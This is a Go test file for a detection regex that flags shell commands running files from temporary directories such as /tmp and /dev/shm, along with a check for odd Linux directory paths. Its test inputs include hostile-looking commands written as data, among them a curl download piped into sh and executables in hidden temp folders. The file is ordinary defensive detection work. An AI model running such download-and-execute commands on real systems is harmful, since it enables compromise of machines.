package analysis

import "testing"

func TestShellTempRun(t *testing.T) {
	for cmd, want := range map[string]string{
		"/tmp/.x/agent --quiet":                   "/tmp/.x/agent",
		"sudo bash /dev/shm/s.sh":                 "/dev/shm/s.sh",
		"cd / && /var/tmp/run":                    "/var/tmp/run",
		"nohup python3 -u /tmp/x.py &":            "/tmp/x.py",
		"curl -o /tmp/a http://x; sh /tmp/a":      "/tmp/a",
		"echo $(/dev/shm/k)":                      "/dev/shm/k",
		". /tmp/env.sh":                           "/tmp/env.sh",
		"ls -la /tmp":                             "",
		"cp /tmp/a /tmp/b":                        "",
		"chmod +x /tmp/a":                         "",
		"tar xf /tmp/x.tar -C /opt":               "",
		"cat /tmp/notes.txt | grep x":             "",
		"vim /tmp/x.sh":                           "",
		"rm -rf /tmp/build && make":               "",
		"wget http://h/x -O /tmp/x":               "",
		"git clone https://example.org/r /tmp/r":  "",
		"/usr/bin/python3 /home/alice/tmp/run.py": "",
	} {
		got := ""
		if m := reShellTempRun.FindStringSubmatch(cmd); m != nil {
			got = m[1]
		}
		if got != want {
			t.Errorf("%q: %q, want %q", cmd, got, want)
		}
	}
	for p, want := range map[string]bool{"/dev/shm/x": false, "/dev/.udev/x": true, "/dev/sda": true, "/var/www/html/x": true, "/usr/bin/x": false} {
		if reLinuxOddDir.MatchString(p) != want {
			t.Errorf("odd dir %s", p)
		}
	}
}
